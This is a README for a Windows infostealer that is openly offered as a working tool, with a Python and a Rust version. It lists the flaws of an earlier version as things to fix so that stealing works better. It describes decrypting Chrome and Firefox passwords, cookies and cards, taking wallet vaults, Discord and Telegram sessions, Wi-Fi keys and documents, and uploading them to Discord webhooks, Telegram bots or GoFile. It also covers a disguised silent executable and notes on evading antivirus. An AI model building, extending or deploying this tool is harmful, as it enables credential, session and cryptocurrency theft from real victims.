# infostealer v2

Windows-focused, modular infostealer. v1 (`legacy/infostealer.py`) was a
single-file high-school project; this version carries the same idea into
something that actually runs and can be tested.

## Real bugs in v1

| # | Problem | Effect |
|---|---------|--------|
| 1 | `os.mkdir(save_path)` | `FileExistsError` on a second run, never starts |
| 2 | unconditional `creationflags=0x08000000` | `ValueError` off Windows |
| 3 | cookies copied raw | DPAPI/AES encrypted, **useless** without decryption |
| 4 | `Local State` / master key never read | no decryption at all, only encrypted blobs |
| 5 | `Login Data` (saved passwords) never collected | the most valuable data missing |
| 6 | MetaMask `Local Extension Settings` copied raw | vault unusable |
| 7 | full `tdata` copy | hundreds of MB of cache |
| 8 | Discord tokens unvalidated, duplicated, malformed `discord.txt` | dead tokens, unreadable dump |
| 9 | `send_file()` ignores its `url` argument, empty token/folder | GoFile upload fails silently |
| 10 | legacy `store1.../uploadFile` endpoint | GoFile now needs `api.gofile.io/servers` |
| 11 | single-part `.zip` | Discord 10 MB / Telegram 50 MB limits break the upload |
| 12 | no error handling | one `PermissionError` kills the whole run |
| 13 | no mutex / persistence / anti-VM | double runs, no foothold |
| 14 | no screenshot, clipboard, Wi-Fi, Steam, system info | - |

## Structure

```
start.py                 entry point (--dry-run needs no config)
stealer/config.py        webhook/token + collection toggles (env-overridable)
stealer/util.py          paths, copying, zip, logging
stealer/dpapi.py         CryptUnprotectData via ctypes (no pywin32)
stealer/browser/chromium.py  v10/v11/v20 AES-GCM decryption, cookies/logins/cards
stealer/browser/firefox.py   key4.db + logins.json (firepwd port)
stealer/wallets.py       extension wallets + desktop wallet files
stealer/discord.py       token discovery + API validation/enrichment
stealer/telegram.py      filtered tdata
stealer/steam.py         SSFN + config
stealer/wifi.py          cleartext Wi-Fi via netsh
stealer/sysinfo.py       system, AV, IP/geo, screenshot, clipboard, VM check
stealer/docs.py          document harvesting (size/count capped, deduplicated)
stealer/upload.py        GoFile / Discord webhook / Telegram bot
stealer/main.py          orchestration
```

## Usage

```bash
pip install -r requirements.txt
python start.py --dry-run          # collect + zip, no upload
python start.py                    # send to the configured channels
python start.py --no-upload --keep # keep the archive for inspection
```

Upload targets come from `stealer/config.py` or environment variables:

```bash
export ST_DISCORD_WEBHOOK="https://discord.com/api/webhooks/..."
export ST_TELEGRAM_TOKEN="123:ABC"; export ST_TELEGRAM_CHAT="111"
export ST_GOFILE_TOKEN="..."
```

Individual collectors are disabled with flags such as `ST_BROWSERS=0`,
`ST_WALLETS=0`.

## Build

Run `build.bat`, which produces `dist\svcnotify.exe` (`--onefile --noconsole`).
Running it as SYSTEM on the target also unlocks the Chrome v20
(App-Bound Encryption) key; as a normal user only v10/v11 decrypts.

## Test

```bash
pip install -r requirements.txt
python -m unittest discover -s tests -v
```

The tests bypass DPAPI (keys are injected) and cover Chrome GCM, Firefox
3DES + PBES2/AES, cookie/card export, size/extension filters, archive splitting
and upload error propagation.

## Rust port

`rust/` is the same collectors in Rust: a single 3 MB exe, static CRT, no DLLs,
12 tests, verified end-to-end with DPAPI/AES-GCM in a VM. Details and AV
measurements: `rust/README.md`.

## Out of scope / next steps

- Chrome v20 needs SYSTEM for the machine-scope `app_bound_encrypted_key` layer
  (those cookies are skipped in a user context).
- Firefox profiles with a master password are skipped.
- `.kdbx` (KeePass) and file vaults are only carried as files, never opened.
- Signature evasion (garble/icon/PE munging) is not in this repo; Defender
  still flags the unsigned binary.
